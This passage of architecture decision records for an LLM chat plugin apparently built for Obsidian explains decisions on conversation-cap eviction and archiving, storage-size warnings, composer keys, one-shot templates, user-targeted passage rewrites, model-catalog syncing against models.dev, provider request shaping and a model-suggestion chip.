The failure needed all three, but each is wrong on its own terms. Eviction is a destructive write reached through a control that looked like a preference; the engineering principle "a write that can destroy content is a distinct operation" (ADR-159) was never applied to it, because from `persist`'s side it is one line about a cap.

**Decision.**

**A field being typed in is not a setting.** `ui/numberSetting.ts` holds the one rule: `parseNumberSetting` (pure — floor, optional ceiling, integer or decimal, and whether an empty field means *unset* rather than *invalid*) and `bindNumberSetting`, which shows the stored value and commits **on blur or Enter**. A rejected entry restores the stored value instead of clamping to something the user never typed. All six numeric settings fields go through it; `settings.ts` holds no `parseInt` any more. Closing the settings tab destroys the input before `blur` fires, so the binder returns its commit function and `PythiaSettingTab.hide()` runs the pending ones before flushing the debounced save.

**Only a conversation write applies the cap.** `persist({ evict })` now defaults to **off**; `saveConversations()` is the single caller passing `true`. A settings save and a secret save cannot delete a conversation at all — which is what makes the transient value harmless even if one is committed.

**Lowering the limit names what it deletes and asks.** `countEvictions` (pure, in `persistence.ts`) reports how many conversations a cap would remove, derived from `evictConversations` itself rather than from a second copy of its protection rules — a dialog that promises one number while the write performs another is worse than no dialog. Above zero, `ConversationCapModal` states the count and what survives (starred, open, merge target); Escape and the outside press count as no, and a cancelled dialog puts the stored limit back in the field. Only a confirmation writes, through `saveConversations` — the one save that evicts.

**Both settings descriptions say "deleted permanently"** and name the three protections. The old wording, "oldest non-starred conversations are removed when the limit is reached", reads like a cache eviction.

**Consequences.**
- The cap no longer applies the instant it is lowered by a settings write; it applies on the next conversation save, or immediately when the user confirms the dialog. That is the point — deletion follows a decision, not a keystroke.
- A conversation count above the cap can now persist for a while (between a confirmed lowering and the next conversation write). Nothing reads the cap except the eviction, so nothing else notices.
- `parseNumberSetting` rejects rather than clamps, so a field that is temporarily out of range simply snaps back on blur. Rejecting with no message is acceptable here only because the stored value reappears in the field — the user sees that the entry did not take (principle 2: silence is a bug).
- Not done, deliberately: **the default limit is still 200 and eviction is still silent when reached through normal use.** A conversation deleted because the 201st arrived gets no more warning today than it did before. The honest options are a much higher default, an archive-to-note step before deleting, or unlimited by default with a size warning — a product decision, recorded as engineering-review #291, not smuggled in with a bug fix.


---

### ADR-172 — The limit archives before it deletes, and "no limit" is an empty box

**Date:** 2026-09-18
**Status:** Accepted — closes engineering-review #292, which ADR-171 deliberately left open

**Context.** ADR-171 stopped the conversation cap from deleting while a number was being typed. It did not change what the cap *is*: at 200 conversations, the 201st still deleted the oldest unstarred one, permanently, with nothing said and nothing left. Two things were wrong with that, and one with how the limit was expressed.

**Decision 1 — a conversation is written to the vault before it is dropped.**
`archiveBeforeEviction` (**on by default**) and `archiveFolder` (`Pythia/Archive`). `NoteWriter.archiveConversationNote` writes one note per conversation: frontmatter Obsidian can query (`type`, `conversation`, `created`, `updated`, `provider`, `model`, `messages`, `archived`, `source` deep link, `context`) and the full transcript under `## You` / `## Pythia` headings, citation markers stripped. The builders are pure (`services/conversationArchive.ts`) and tested.

The vault is the durable store; `data.json` is a working file. Making eviction a **move** rather than a loss is what turns the cap back into a housekeeping setting — and it is why the default is on. A user who never opens the settings is exactly the user this protects.

**The order is the decision.** `applyCap` archives first and drops only what was written:

- a failed write **keeps** the conversation (`data.json` stays over the cap until the vault can be written — the right way round for a limit whose only job is to save space),
- `archiveConversationNote` goes through `createNote`, which refuses an existing path, and `archiveNotePath` suffixes until the path is free: two conversations may share a name and a day, and overwriting one with the other would destroy exactly what the archive exists to preserve,
- **both outcomes speak.** Archived, deleted-because-archiving-is-off, and could-not-archive each raise a `Notice`. Silent eviction is the bug this pair of ADRs is about (principle 2).
- One eviction at a time (`evicting` flag): `persist` can be re-entered while the archive is writing, and the second pass would archive the same conversation twice.

`partitionEvictions` returns `{ kept, removed }` and is now the one rule — `evictConversations` and `countEvictions` are both expressed through it, so the archive writes exactly the conversations the dialog counted and the eviction drops.

**Decision 2 — "no limit" is an empty field, not the number 0.** `maxConversations === 0` remains the stored form (no migration, and `evictConversations` already treats `cap <= 0` as unlimited), but the settings field shows **an empty box** for it, with a `no limit` placeholder. A value the user has to know means "unlimited" is a magic number: the reporter in ADR-171 typed exactly that, correctly, and lost their conversations on the way to it. The two representations meet in one place — `capFieldValue` and the field's `read` in `ui/conversationCapSetting.ts` — and nowhere else. The message cap gets the same treatment, because two "unlimited" conventions in one settings pane would be worse than either.

**Consequences.**
- The cap now costs vault I/O when it fires. It fires rarely (once per conversation past the limit), and the write is one note.
- The archive folder grows without bound by design. That is the point: it is Obsidian's problem now, in a format Obsidian can search, and it is the user's to prune.
- Typing `0` still parses and still means no limit; the field normalizes itself to empty on commit, so the magic number cannot be *read back* even when it can be typed.
- `settings.ts` crossed its ceiling twice during this change and was extracted twice: `ui/conversationCapSetting.ts` now owns the field, its dialog and the empty-box rule. 565 → 528 lines across ADR-171/172.
- Not done: **an explicit delete is still an explicit delete.** `DeleteConversationModal` does not archive — the user asked for that one, and filling the vault with notes for deliberate deletions is a different feature with a different default.

---

### ADR-173 — The delete dialog offers the archive

**Date:** 2026-09-18
**Status:** Accepted — closes engineering-review #293

**Context.** ADR-172 made the *automatic* eviction archive first. That left `DeleteConversationModal` as the only remaining path that destroys a conversation with no copy anywhere — and ADR-172 argued for leaving it alone, on the grounds that a deliberate delete is intent and that filling the vault with notes for deliberate deletions is a different feature.

Half of that still holds: it should not be automatic. The other half was wrong. "The user meant it" answers whether to ask; it does not answer *what to offer*. The moment of deleting is the only moment anyone knows whether this particular conversation mattered, and that is exactly when the cheapest possible save is worth one button.

**Decision.** Three buttons: **Archive** (`mod-cta`, leading) · **Delete** (`mod-warning`) · **Cancel**, with a hint line naming the folder. Archive writes the note and then removes the conversation; Delete removes it as before.

- **It is a choice, not a setting.** `archiveBeforeEviction` governs the automatic path, where nobody is present to be asked. Here somebody is, so the dialog asks rather than remembering a preference the user set months ago for a different conversation.
- **Both are one tap.** A safe option that costs an extra step (a checkbox to tick first, a second confirmation) is one people learn to skip, which would leave the dialog's safe path unused and the appearance of safety in its place.
- **Fail-closed, the same rule as the eviction.** `ConversationService.archiveConversation` returns `false` when the note could not be written, having already said why; the caller then does not delete. The conversation stays, which is the only acceptable outcome when the copy does not exist.
- **`archiveFolderOf(settings)`** now resolves the folder for all three callers (the eviction, the limit's dialog, this one). It was written out twice during ADR-172 and would have been three times here — the fallback for a cleared setting is one fact.

**Consequences.**
- Deleting is now a two-option decision, so the dialog is a beat slower to read. Acceptable: it is the one dialog in the plugin whose wrong answer cannot be undone.
- The archive folder can now grow from deliberate deletions too. Still Obsidian's problem to search and the user's to prune (engineering-review #294 is the readout that would make its size visible).
- No new setting. If "always archive on delete" turns out to be what people want, the dialog's own usage is the evidence for it, and a remembered default can be added later without changing the two actions.

---

### ADR-174 — The limit is measured in bytes, and the list is paged

**Date:** 2026-09-18
**Status:** Accepted — closes engineering-review #295–#297; the design it defers is #298

**Context.** ADR-171 to ADR-173 made the conversation cap safe. None of them asked whether its number was right, or what it was protecting against. Measured with the new `scripts/bench-store.mjs` (real functions, synthetic ~22 KB conversations; Node on a dev machine, so Obsidian mobile is several times slower):

| vault | data.json | rewrite per turn | startup parse |
|---|---|---|---|
| 200 | 4.5 MB | 19 ms | 12 ms |
| 450 | 10 MB | 45 ms | 23 ms |
| 1 000 | 22 MB | 87 ms | 66 ms |
| 2 000 | 45 MB | 179 ms | 133 ms |

**Decision 1 — the default cap is 450, and a vault still on 200 moves to it.** 200 capped `data.json` around 4.5 MB, an order of magnitude below where anything is felt: the default was deleting conversations for no gain. A saved 200 is migrated because it is the fingerprint of never having touched the field, and raising a cap can only ever keep more. Any other stored value, including `0`, is the user's.

**Decision 2 — the warning is a size, because the cost is a size.** The limit counts conversations; the price is bytes, since the whole file is rewritten after every message and a synced vault moves all of it again. A hundred long research conversations outweigh a thousand short ones, so a conversation count cannot be the trigger. `services/storageSize.ts` (pure, tested) holds `warn` at 25 MB and `high` at 50 MB, both read off that table — where a turn starts costing tens of milliseconds, and where that has roughly doubled and the startup parse is felt.

It surfaces twice, deliberately unequal: the settings tab **always** prints `Storage: 23.4 MB in data.json, 1 040 conversation(s)` under the limit — the number is the reason the setting exists and nothing else in the app exposes it — and a `Notice` fires once per load only at `high`. A warning the user has already acted on, repeated every launch, is how people learn to dismiss warnings. A size that cannot be read prints nothing rather than a zero: an invented number here would read as reassurance.

**Decision 3 — the browse listing is paged, and forks are indexed once.** Search has been capped at `SEARCH_RESULT_LIMIT` since ADR-170; the empty-query listing had no cap, so opening the panel built a row, a sub-line and three listeners for **every conversation in the vault**. Worse, it looked up each source's forks with `all.filter(…)` inside the loop over sources — quadratic, 28 ms of pure filtering at 2 000 conversations and 528 ms at 5 000, next to a `forkCounts` map built two lines above for the ⑂ badge.

Now `forksBySource` is built once per list build and both readers share it — the badge is `…get(id)?.length`, so the count and the rows cannot disagree — and `BROWSE_PAGE_ROWS = 50` draws a page with the rest behind a `show more` row that **appends** rather than rebuilds. 50 rather than 20 because the page has to fill a desktop panel, or the control appears before the user has scrolled. A source and its forks are always drawn together, so a page may overshoot: the fork indent means nothing once its parent is on the other side of a page break.

**Consequences.**
- At the new default the numbers are comfortable (10 MB, 45 ms per turn) and the readout stays quiet until roughly 1 100 conversations.
- The thresholds are constants read off one measurement on one machine. They are in a pure module with tests and a documented table so the next person can re-measure with the script rather than argue about the number.
- Paging changes what ↑/↓ can reach: keyboard selection covers the rendered rows, so a conversation past the page needs `show more` first. Search — which reaches everything, capped and ranked — is the way to find a distant conversation, and it is one keystroke away in the same panel.
- **None of this is the fix.** Every message still pays for the whole corpus. `scripts/bench-store.mjs` and `storageSize.ts` exist so that the point where that stops being acceptable announces itself instead of being discovered. The fix is engineering-review **#298** — an index plus one file per conversation — designed there in full, deliberately not scheduled: its real cost is not the storage layer but making `plugin.conversations` a loader rather than a live array, and nothing in a vault at today's sizes has earned that yet.

---

### ADR-175 — Enter writes a line break; Cmd/Ctrl+Enter sends

**Date:** 2026-09-18
**Status:** Accepted

**Context.** The composer sent on Enter and wrote a newline on Shift+Enter — the chat-app convention. It is the wrong one here. What is being written is a *prompt*: a paragraph, a pasted list, a constraint added after a second thought. Enter-to-send makes the most-pressed key in the textarea the irreversible one, and hides the key you actually want behind a modifier that is announced once, in a placeholder, that disappears the moment you start typing.

The asymmetry decides it. A stray line break costs nothing — you carry on typing. A stray send costs an API call, a half-written prompt in the transcript and a delete to clean up (and until ADR-160's compare bar existed, a fork to recover from). The recoverable outcome belongs on the unmodified key.

**Decision.** `composerKeyAction` (`ui/composerKeys.ts`, pure and tested):

- **Enter → line break.** Shift+Enter too; there is no second send modifier to remember.
- **Cmd/Ctrl+Enter → send.** Kept because a keyboard user needs some send that is not the mouse, and it is the shortcut every editor-shaped composer uses for "commit this block".
- **An IME's Enter is never a send**, with or without the modifier: it commits a candidate, and sending there would fire mid-word with the composition uncommitted. `isComposing` guarded the old send and still guards this one.
- The rule is a pure function rather than three conditions in a keydown handler, because it is a rule: `sidebar.ts` only wires it, and the IME and modifier cases are asserted without a DOM.

**The placeholder names the shortcut only where one exists.** `composerPlaceholder(isMobile)` drops the hint on a phone — there is no modifier key there, and the send button is a thumb away — and the desktop string lost its "Shift+Enter for new line" half, which now describes the default rather than an escape hatch.

**Consequences.**
- Muscle memory built on every other chat app now inserts a newline instead of sending. That is the intended cost, paid once; the failure is visible and free to undo, which is the opposite of the one it replaces.
- The Send button becomes the primary send on both platforms, which is what it already was on mobile.
- Not changed: `PromptInputModal` still confirms on Enter. It is a modal with one field and a confirm button, where Enter-confirms is the platform convention and the text is short by construction.
- A per-user "Enter sends" setting was considered and rejected for now: it doubles the send path, and the question this ADR answers is which behaviour is correct, not which is popular. If it comes back it will come back as a setting with a stated default, not as a toggle to avoid deciding.

---

### ADR-176 — A shared label is not a shared number

**Date:** 2026-09-18
**Status:** Accepted — the naming half of engineering-review #273; the measurement stays open

**Context.** Two settings offer the same three words, `strict` / `balanced` / `loose`, and both were typed `RelatedSimilarity`:

- `relatedSimilarity` — how close two **conversations** must be to appear under "Show similar". Resolved by `relatedMinScore(preset, modelId)` against floors **measured per embedding model** (ADR-169), because the multilingual model scores every pair ~0.08 hotter than the English one.
- `vaultContextSimilarity` — how close a **note chunk** must be to the question to enter the prompt. Resolved by `vaultRetrievalMinScore(preset)` against 0.5 / 0.35 / 0.2 — three constants nobody has ever measured.

The code already kept the two maps apart, with a test that fails if they are merged (ADR-169). The **name** said the opposite: a type called `RelatedSimilarity` sitting on the vault-context field reads as though the measured related floors govern vault retrieval too. They never did, and only one of the two has evidence behind it.

**Decision.** The type is named for what it is — a label, not a question. `RelatedSimilarity` → **`SimilarityPreset`**; `RELATED_SIMILARITY_PRESETS` → `SIMILARITY_PRESETS`; `DEFAULT_RELATED_SIMILARITY` → `DEFAULT_SIMILARITY_PRESET`. The two resolvers keep their specific names (`relatedMinScore`, `vaultRetrievalMinScore`) — those are correct, and they are where the difference lives. `relatedFloors` stays on the embedding model: those floors really are related-specific.

Both settings fields now say in one line which they are and what backs them, so the unmeasured one is unmeasured *in the place someone would change it*.

The settings label gains the question rather than the jargon: **"Related conversations — how close a match counts"**. The vault-retrieval preset has no settings-tab control at all (`data.json` only), which is the right way round while it is the unproven one — a control implies a calibration that does not exist yet.

**Consequences.**
- Pure rename plus comments; no behaviour, no persisted key, no migration. Settings keys (`relatedSimilarity`, `vaultContextSimilarity`) are untouched on purpose — renaming those would mean a data migration for a readability fix.
- The measurement question is **not** answered here. `vaultRetrievalMinScore` still rests on three chosen numbers; engineering-review #273 stays open and wants its own probe, like `scripts/measure-related.mjs` did for conversation pairs. This ADR only stops the names from claiming otherwise.

---

### ADR-177 — A template applied to a running conversation is a one-shot

**Date:** 2026-09-18
**Status:** Accepted

**Context.** One verb did two jobs. Creating a conversation *from* a template means "this conversation is this template" — the fields belong to it, permanently, and that is right. Applying a template *to* a conversation already running means "do this one thing now" — and it did the same permanent thing:

```ts
conv.systemPrompt = tpl.systemPrompt;   // and templateId, provider, model,
conv.maxTokens    = tpl.maxTokens;      // maxTokens, temperature, effort,
conv.writeMode    = tpl.writeMode;      // resumeMode, writeMode, contextNotes
```

Nine fields overwritten, no record of what they were, no way back. Applying a "Term Note" template to write one glossary entry left the conversation on that template's cheap model with its 2 000-token cap **for every later answer** — a truncation three turns later with no visible cause. It also silently dropped `output_folder`, which is only read when a template *creates* a conversation, so the one field the user set to control where notes land did not apply on this path at all.

Two smaller things fell out of the same confusion: the settings a template changed were invisible (engineering-review #258), and `Message.templateId` — documented as "the template active when this answer was produced" — could only ever mirror the conversation's.

**Decision — the applied template is a layer, not a write.**

`Conversation.pendingTemplate` holds a **snapshot** of what the template contributes, armed when it is applied and spent on the next committed answer. `services/pendingTemplate.ts` is pure and does both halves: `armPendingTemplate` takes the snapshot, `applyPendingTemplate` returns the conversation as *this turn* should be sent — the template's values over a clone, the conversation's own for everything it does not set, notes unioned with the user's first.

- **Nothing is stored.** This is engineering principle 6 — inherited stays inherited — applied to a whole template rather than one override. The resolution chain gains a layer: `pendingTemplate ?? conversation ?? settings ?? model default`.
- **A snapshot, not the path.** An edit to the template file between arming and sending must not change the turn under the user — the same reasoning as ADR-163's per-message cost.
- **Sent as a clone**, the way a comparison candidate already is (ADR-160) and an auto-armed web search already is (ADR-099). No provider changes: they receive a conversation and read it.
- **Cleared on a committed answer, not at send start.** An errored or empty reply leaves it armed, so the retry is the same shape.
- **One-shot, re-armed by hand.** "Applied until removed" was the alternative and is a two-line change in the clear step; the user asked for re-adding, and a template that expires cannot outlive the reason it was applied.
- **`templateId` on the answer becomes true**: it records the template that actually shaped that turn, so the sources row under the answer needed no change and now reports something the conversation's own field could not.
- **Visible while armed**: a pill leading the reference row, `Term Note ✕`, with no `[[ ]]` brackets — it is not a note in context, it is the thing shaping the turn — and its ✕ is how you disarm without sending.
- **Validated on the read path** (`sanitizePendingTemplate`). It reaches the send path directly: its `systemPrompt` becomes the prompt and its `writeMode` decides which tools the model gets. A malformed one is dropped, not repaired — losing an armed template costs one re-apply, and re-arming is the whole gesture.

**Consequences.**
- Creating from a template is unchanged: those fields still belong to the conversation.
- `resume_mode` in a template no longer applies on this path. It is the one field with no per-turn meaning — history selection is a property of the conversation, not of one answer — and silently pinning it was part of the bug.
- A conversation that had a template applied before this change keeps those fields; they were written and this ADR does not unwind them. New applications write nothing.
- The armed template survives a reload, because it is on the conversation and persisted. That is intended: arming is a deliberate act and the pill is on screen to say so.
- Engineering-review #258 shrinks again: the template's effect is visible *before* the send as a pill, and *after* it on the answer. What remains is reading the prompt text itself.

---

### ADR-178 — Rewriting a passage: the user picks the target, the model proposes, the write is its own step

**Date:** 2026-09-18
**Status:** Accepted

**Context.** The scenario is ordinary and had no path through Pythia: a note is open, the user talks to Pythia about part of it, and then wants that part changed. Everything for it existed except the one thing that matters. `Send selection to Pythia` starts a *new* conversation, throwing away the discussion that is the whole point. `rewrite_note` replaces a note **entirely**. `Insert into note` writes at wherever the cursor happens to be. Nothing could say *this passage, that answer*.

**Decision — an action, not a tool.**

The obvious implementation is a fourth write tool, `rewrite_selection`, called by the model. It is the wrong one: a tool means the **model** chooses the target, which means re-identifying the passage by its text at write time. ADR-096 spent three rounds on exactly that for fork selections, where the cost of a miss was a highlight that did not paint. Here the cost of a miss is a paragraph overwritten somewhere else in the user's note.

So the target is captured, not found:

1. **The user arms it from the editor** — a command and a context-menu item on a selection — which records `{ path, from, to, text }`: the range *and* the passage that was in it. `Conversation.pendingRewrite` holds it.
2. **It stays armed** until applied or dismissed. Unlike ADR-177's one-shot template, a rewrite is iterated — "shorter", "keep the second sentence" — and each answer while a target is armed is another proposal for the same passage.
3. **The passage rides in the message, not the system prompt**, wrapped in `<rewrite_passage>` with an output-only instruction, so a follow-up turn can still see what is being rewritten.
4. **The answer is a proposal.** Nothing is written when it arrives. A card under it offers *Replace in note · Copy · Discard* — a write that can destroy content is a distinct, named operation (ADR-159's corollary), and here the destruction would be of the user's own prose.
5. **Verify, then write.** `targetState` compares the range's current text against what was captured — **exactly**, no trimming, no whitespace normalization. `ok` writes; `stale` and `gone` refuse and say which, leaving the answer on screen to paste by hand. "Close enough" is the wrong test when the thing being replaced is a range: if the note moved by one character, the range already points at the wrong text.
6. **Through the open editor where possible**, because `editor.replaceRange` is one undo step and undo is the user's real safety net. A closed note is opened first rather than written blind.

`services/rewriteTarget.ts` holds the rule as pure functions over a string — `rangeText`, `targetState`, `replaceRange`, `targetLabel` — so the whole of it is tested without an editor.

**Two extractions paid for the change**, under the ADR-097 ratchet, and both were overdue:

- **`ui/referenceEntries.ts`** — which pills the reference row shows, and in what order, as a pure function. The row had quietly accumulated four unrelated things (attachments, outputs, auto-retrieved vault notes, the armed template) inside a DOM builder. The armed rewrite is the fifth, and it is a rule now, with tests. `sidebar.ts` 1730 → 1716.
- **`ui/editorSelectionEntries.ts`** — all three things a selection in the editor can do, together. Two of them were screens apart in `main.ts` and had drifted into near-copies. `main.ts` 602 → 564.
- `shouldAutoArmSearch` also moved into `services/sendPolicy.ts`: a four-term rule with no DOM in it, previously untestable where it sat.

**The locale tables are grandfathered** at 620 lines rather than split today. A line in `locales/*.ts` is one user-visible string, so the budget there measures vocabulary, not the structural discipline ADR-097 exists to bound. Splitting them per feature area is the real fix and is recorded as engineering-review #301.

**Consequences.**
- No `writeMode` involvement: this is not a model tool, so it works in a conversation where the model has no write tools at all. That is correct — the user is the one writing.
- A stale refusal will happen on a synced vault, and the message says which of the two reasons it was, because "nothing happened" is the failure this plugin has already been bitten by (principle 2).
- Applying is once: the card's affordance is spent and the target disarmed. Re-arm to apply again.
- Not built: multi-selection rewrites, and a diff view of what would change. The card shows the proposal as the answer already renders it; a real diff is a bigger piece and wants its own decision.

### ADR-179 — The model catalog is checked against models.dev: facts by PR, decisions by issue

**Status:** Accepted — 2026-09-18

**Context.** ADR-163 gave prices an update path: a weekly workflow pulls models.dev and opens a PR. The catalog those prices hang off (`MODEL_CATALOG` in `models/knownModels.ts`) had none. It only changed when someone remembered, and the first comparison against models.dev showed what that costs: `mistral-large-latest` and `mistral-small-latest` were still at 128K where upstream says 262K and 256K, three offered OpenAI models (`gpt-4.1-nano`, `o3-mini`, `o4-mini`) are deprecated upstream, and the OpenAI list stops at o3-pro while upstream carries the whole GPT-5 line.

The obvious copy of ADR-163 — regenerate the catalog from upstream — is wrong, because a catalog row is not data about a model. Besides the id and window it carries an abbreviation, a `MODEL_PROFILE`, a localized `MODEL_GOOD_FOR` line, and flags (`isReasoning`, `isMistralReasoning`, `noTemperature`, `supportsEffort`) that decide what the *code* sends to the provider. None of that can be generated, and the tests already refuse a catalog model without its profile, guidance and price.

**Decision — split what the script may write from what it may only say.**

1. **Facts are rewritten, through a PR.** `contextWindow` is the provider's number and involves no judgement. `scripts/update-models.mjs` rewrites each differing value in place on its catalog line; `.github/workflows/update-models.yml` opens a PR (`chore/update-models`, `add-paths: models/knownModels.ts`). `formatWindow` is the gate: anything but a positive safe integer throws, because `contextWindow: NaN` compiles. A catalog model with no upstream row fails the run, exactly as in the price script.
2. **Decisions are reported, in one standing issue.** New upstream models and deprecated offered models go into *Model catalog: upstream changes*, rewritten each run and closed when empty. The script never adds, hides or removes a model. For each new model it suggests a catalog row with the flags read from upstream, marked as a starting point to check.
3. **"New" means newer than what we carry.** A candidate is an upstream chat model (text in, text only out, tool calls), not deprecated, not a dated snapshot of an alias, released on or after the newest release date among the provider's catalog models. Same-day siblings count, since a family ships together. The trade-off is deliberate: adding the newest model moves the line past older candidates, so those drop out of the issue — but only after the maintainer has looked at them in the same list. The alternative, a committed list of declined ids, is a second file to maintain for every model nobody wants.
4. **Deprecated means *hide*, never delete.** The issue says `hidden: true`: a conversation on a retired model keeps its label, its price and its context window.
5. **One module for the shared facts.** `scripts/modelsDev.mjs` holds the source URL, the provider map, `UPSTREAM_IDS`, `NO_UPSTREAM`, `readCatalog` and the lookup; `update-pricing.mjs` imports and re-exports them. A renamed upstream id is now fixed once, for both.

**The first run, applied in this change.** Five windows updated: `gpt-4.1`/`-mini`/`-nano` 1M → 1,047,576, `mistral-large-latest` 128K → 262,144, `mistral-small-latest` 128K → 256,000. The report listed 24 new models and the three deprecated ones; they are left to the issue.

**Consequences.**
- A larger window lets `trimHistoryToBudget` send more history. That is the point, but it also means a wrong upstream value makes long conversations fail at the provider, which is why the PR body tells the reviewer to check the provider's docs.
- Upstream strings reach the issue only as ids matching `^[a-z0-9][a-z0-9._-]{0,63}$`; model names and descriptions are never copied. Same trust reasoning as engineering-review #287, plus `issues: write`.
- Not built: the script does not check other flags (`noTemperature`, reasoning) of existing models against upstream. The OpenAI o-series shows why — upstream says `temperature: false`, our row has no `noTemperature`, and that is correct, because `isReasoning` is what drops temperature for OpenAI. The flags mean what the code does with them, not what upstream calls them.

**Addendum (same day) — the first curation, and what `contextWindow` means.** Issue #173 was worked the same day. Two things came out of it.

*The window is the input-side limit.* For GPT-5 models models.dev reports `limit.context` 400K with `limit.input` 272K (1.05M / 922K for the larger ones): the provider caps the prompt separately, and `context` is prompt plus answer. `trimHistoryToBudget` budgets history as `contextWindow − output budget − system prompt`, so a 400K window with a 16K budget would let a long conversation send 384K into a 272K limit and fail at the provider. `upstreamWindow` now prefers `limit.input` where upstream gives one, for the sync, the suggested rows and the report alike. No committed model had an input limit, so no existing window changed. The cost is conservative: the budget subtracts the output from a number that already excludes it, which trims a little early. That is the right direction to be wrong in.

*The selection.* Hidden, not deleted: `gpt-4.1-nano`, `o3-mini`, `o4-mini`. Added: `claude-fable-5-1`, `gpt-5.6`, `gpt-5.4-mini`, `gpt-5.4-nano`, `mistral-medium-latest`, each with profile, guidance and a price row from `update:pricing`. Not added, and left in the issue: the `-pro` and `-codex` variants, `gpt-5.6-luna`/`-sol`/`-terra` (flagged experimental upstream, with nothing saying what distinguishes them), `gpt-6-astra`, and the GLM models on Mistral. Adding `gpt-5.6` moved the OpenAI cut-off to 2026-07-09, so the 24 candidates are now 6.

*The flags, checked against what the providers are sent rather than copied from upstream.*
- GPT-5 gets `isReasoning`: it rejects `temperature` and `max_tokens` exactly like the o-series, and takes `reasoning_effort`. The o-series guard test now reads `/^(o\d|gpt-([5-9]|\d\d))/`.
- `mistral-medium-latest` does **not** get `isMistralReasoning`, although upstream says `reasoning: true`. Its reasoning options (`none` · `high`) and its temperature support are those of `mistral-small-latest`, which has never had the flag. The flag means *Magistral-like*: no temperature and the reasoning token budget. Medium is neither.

*The OpenAI default.* `DEFAULT_SETTINGS.defaultOpenAIModel` moves from `gpt-4o` to `gpt-5.4-mini`, the cheap GPT-5 tier added above. A default is a starting value, not a migration: a saved `defaultOpenAIModel` is the user's, so an existing vault keeps whatever it stored. A new test requires every provider's default to be a selectable (non-hidden) catalog model, so hiding a model can never strand the default.

### ADR-180 — What a provider is sent follows the model, not the SDK's types

**Status:** Accepted — 2026-09-18 (engineering-review #303, #304)

**Context.** Two request-shaping rules had outlived the models they were written for. Both came to light while curating the catalog (ADR-179 addendum).

- *Mistral effort.* `MistralService` sent `reasoningEffort` whenever a level was set, on every model, because "the installed SDK's types" allow it. They allow six values on any model. Mistral's documentation allows two, `none` and `high`, and only on the adjustable-reasoning models (Small, Medium). Magistral always reasons and takes no effort parameter. Pythia's `EffortLevel` is `low` · `medium` · `high`, so two of the three levels were never valid values, and on Large and Codestral none of them were. `parameterSupport` claimed `effort: true` for every Mistral model, so the header offered a control that meant nothing there.
- *OpenAI system role.* `noSystemRole = isReasoningModel(model)` folded the system prompt into a `[System instructions]` user turn for every reasoning model. That was right for o1-mini, the one model that lacked a system role. Every reasoning model in the catalog now (o3, o3-pro, o4-mini, GPT-5) accepts a system message, which OpenAI treats as a developer message. A prompt folded into a user turn carries less weight than one in that role. The same flag also chose `max_completion_tokens`, tying two unrelated facts together.

**Decision.**

1. **One function decides what Mistral is sent: `mistralReasoningEffort(model, level)`** in `models/knownModels.ts`. It returns `"none"` for `low`, `"high"` for `medium` and `high`, and `undefined` on any model without `supportsEffort`. `MistralService` sends what it returns and nothing else. `supportsEffort` now marks Mistral's adjustable models too (Small, Medium), so one catalog flag answers "does this model take an effort parameter" for both Anthropic and Mistral, and `parameterSupport("mistral", …)` reads it. A test runs every Mistral catalog model through every level and fails if anything outside `none` · `high` · nothing comes out. A second test fails if the header and the wire disagree about which models take effort.
2. **`medium` folds up, not down.** Asking for medium effort and getting none would silently turn reasoning off. Getting high costs more tokens but keeps the behaviour the user asked for.
3. **`noSystemRole` is removed.** A reasoning model's request starts with `role: "system"`, as for any other model. `max_completion_tokens` is chosen by `isReasoningModel` directly.
4. **`update-models` suggests the right Mistral flag.** A reasoning model with an effort option suggests `supportsEffort`. One without suggests `isMistralReasoning`, which is the Magistral case.

**Consequences.**
- The header shows the level the user chose (`Niedrig`), while Mistral receives `none`. That is intended: the segment shows the instruction, and this function translates it. The alternative, a provider-specific set of levels, would break ADR-048's rule that one `EffortLevel` is valid for every provider.
- A pinned effort on a Mistral Large conversation is kept but shown as `—`, like an effort on Haiku (ADR-165).
- Neither change has been run against the live APIs. The Mistral mapping follows the documentation, and the system role follows OpenAI's documented behaviour for reasoning models.

### ADR-181 — The prompt optimizer suggests a model: the model rates, Pythia picks

**Status:** Accepted — 2026-09-18

**Context.** The optimizer rewrites a prompt before it is sent, and at that moment the user has already asked for help with the send. The idea was to have it also pick the model, for cost. There were three ways to do it wrong. The model could name a model: it does not know this catalog, these prices or which keys the user has, and it invents ids. The pick could be applied silently: nothing this plugin does to a send is hidden, and the turn label would be the only trace. Or the pick could be written onto the conversation: "follows the default" would then turn into "frozen at whatever the optimizer liked once", which is principle 6 broken.

**Decision.**

1. **One call, two answers.** When `optimizerSuggestsModel` is on, the optimizer request asks for one extra final line, `DIFFICULTY: light | standard | deep`, in the same call. There is no second round trip and no extra cost. `parseDifficulty` removes the line before `cleanOptimizedOutput` runs. It only reads the *last* line, so a prompt that happens to mention "difficulty:" is never cut. A missing or unknown rating means no chip, with a debug-log line. The prompt was still optimized, so there is nothing to tell the user.
2. **Pythia picks, by rule** (`services/modelRecommendation.ts`, pure). The rating is mapped to a `MODEL_PROFILE` depth, one tier higher with research mode or ≥ 3 notes, because the prompt alone does not show the material. Candidates are the visible models of the **user's preferred provider** (`settings.defaultProvider`, which needs a key), deep enough, and with a window larger than 1.2× the history. They are sorted by cost tier, then list price (`MODEL_PRICING`), then catalog order, which lists the newest model of a family first.
3. **It says nothing when there is nothing worth saying:** a template armed for the next send names a model (the template wins, as in ADR-177); a PDF is attached and the provider is Mistral; the current model is already adequate and not dearer, which also means no churn between siblings at one price; or a downgrade would cost more than staying. The last case is measured, not guessed. `sendCost` prices one send as the history plus `TYPICAL_ANSWER_TOKENS` of output. Staying is priced at the cache-read rate, switching at the cold input rate. With current prices, an Opus conversation of 150K tokens gets no Haiku suggestion, because re-reading the history cold costs more than the cheaper answer saves. An **upgrade** skips the check: it is suggested for quality, not price.
4. **Offered, never applied.** `.p-model-hint` sits beside Send and reads `→ GPT-5.4 mini ●●○`: the name and the cost as a tier, never dollars (ADR-163 removed the next-send estimate). One tap accepts it (accent fill), a second tap withdraws it. Sending without accepting drops the offer, because it was about that prompt.
5. **One send, never written.** `ModelSuggestionController.layer(conv)` returns a clone with the suggested provider and model, and `applyPendingTemplate` runs over it, so a template's own model wins. The accepted model is spent when the answer commits, and stays for a retry after an error or an empty reply, exactly like ADR-177. The offer lives in view memory, not on the conversation: it belongs to the text in the box and does not survive a conversation switch or a reload.
6. **On by default, one toggle** in the optimizer section: *Suggest a model*. The chip only suggests, so having it on costs nothing, and a user who never opens the settings is the one who benefits from it.

